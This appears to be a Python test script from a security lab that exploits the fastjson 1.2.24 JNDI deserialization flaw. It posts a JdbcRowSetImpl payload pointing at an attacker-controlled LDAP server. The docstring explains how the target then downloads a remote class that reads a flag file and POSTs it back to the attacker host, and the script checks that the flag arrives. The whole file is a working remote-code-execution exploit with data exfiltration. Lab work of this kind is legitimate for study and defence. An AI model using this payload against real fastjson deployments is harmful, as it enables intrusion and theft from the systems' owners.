#!/usr/bin/env python3
"""
L2 · 完整 RCE —— fastjson 1.2.24（端口 19600）

和 L1 只差一个字母：dataSourceName 从 /probe 换成 /L2。
attacker 看到 /L2 就在 LDAP 响应里回 javaCodeBase + javaFactory，
目标 JVM 从 http://attacker:8000/L2.class 下载并加载这个类。
L2 的静态初始化块读取只有容器内才有的 /flag_l2，POST 回 attacker。

注意目标 HTTP 响应仍然是 ERROR —— fastjson 在 lookup 返回后
抛包装异常。别用"响应没报错"判断成败，这是最经典的误判。

判据：attacker 的 /events 里出现 collect，body 含 L2 flag。
"""

from _util import post_json, reset, wait_events, has_collect, result

PORT = 19600
FLAG = "SECLAB{FASTJSON_1224_JNDI_RCE}"
PAYLOAD = {
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://attacker:1389/L2",
    "autoCommit": True,
}


def run():
    reset()
    resp = post_json(PORT, PAYLOAD)
    ok, events = wait_events(lambda es: has_collect(es, "SECLAB"))
    got = ""
    for e in events:
        if e.get("kind") == "collect":
            got = e.get("body", "")
    detail = "flag=%s | 目标响应 %.90s" % (got or "<无>", resp.replace("\n", " "))
    return result("L2 RCE/1.2.24", ok and FLAG in got, detail)


if __name__ == "__main__":
    raise SystemExit(0 if run() else 1)
